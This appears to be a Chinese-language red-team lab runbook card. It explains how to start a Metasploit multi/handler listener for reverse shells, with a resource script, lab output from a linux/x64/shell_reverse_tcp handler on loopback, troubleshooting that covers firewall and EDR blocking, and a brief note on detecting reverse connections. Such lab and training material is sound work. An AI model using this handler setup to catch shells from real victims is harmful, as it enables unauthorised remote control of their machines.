# multi/handler 监听（R-MSF-06）

- 适用系统与版本：Linux；实测 Metasploit Framework 6.5.7-dev（Kali Rolling 2026.3）。
- 前提：已生成对应载荷；`LHOST` 为攻击方地址、`LPORT` 为本机空闲端口。
- 占位符：`<LHOST>`、`<LPORT>`、`<PAYLOAD>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run6.txt` 第 1–19 行；`run4b.txt` 第 1–28 行）。

## handler 资源脚本

```bash
# handler.rc：使用 multi/handler，载荷与生成时一致，绑定本机端口，保持会话后不退出
cat > handler.rc <<'RC'
use exploit/multi/handler
set PAYLOAD <PAYLOAD>
set LHOST <LHOST>
set LPORT <LPORT>
set ExitOnSession false
run -j
RC

# 启动 msfconsole 执行该资源脚本
msfconsole -q -r handler.rc
```

实测输出：

```text
[*] Using configured payload generic/shell_reverse_tcp
PAYLOAD => linux/x64/shell_reverse_tcp
LHOST => 127.0.0.1
LPORT => 4444
ExitOnSession => false
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.
[!] You are binding to a loopback address by setting LHOST to 127.0.0.1. Did you want ReverseListenerBindAddress?
[*] Started reverse TCP handler on 127.0.0.1:4444
```

判读：
- `Started reverse TCP handler on ...` 出现才是监听真正就绪；在 WSL 实测中 msfconsole 从启动到监听就绪需要约 70–90 秒，脚本里如用 `sleep` 至少留 75 秒，或用循环 `ss -lnt | grep -q ':4444 '` 轮询。
- 绑定 `127.0.0.1` 时会有回环警告 `You are binding to a loopback address...`，属预期（同机靶场）。
- `ExitOnSession false` 让监听在会话结束后继续保留，可接多个反连。

## 验证端口已开始监听

```bash
# 确认 handler 正在等待反连，再触发目标侧载荷，避免时序竞态
ss -lnt | grep ':4444 '
```

## 失败输出与下一分支

- 一直没有 `Started reverse TCP handler`：msfconsole 还在初始化（WSL 上慢），等久一点或查 `jobs`。
- 收到连接但无会话：载荷与 `PAYLOAD` 不一致、或被防火墙/EDR 拦截，见 [失败判读.md](失败判读.md)。
- 端口占用：换 `LPORT`，回收端口用 `sessions -k` 或结束进程。

## 对应检测观测

- 本机监听端口属于攻击方行为；目标侧观测点是异常外连（反连）到 `<LHOST>:<LPORT>`，见 [检测观测.md](../Shellcode命令卡/检测观测.md)。

## 来源与许可

- 实测来自 Metasploit Framework 6.5.7-dev（BSD）。
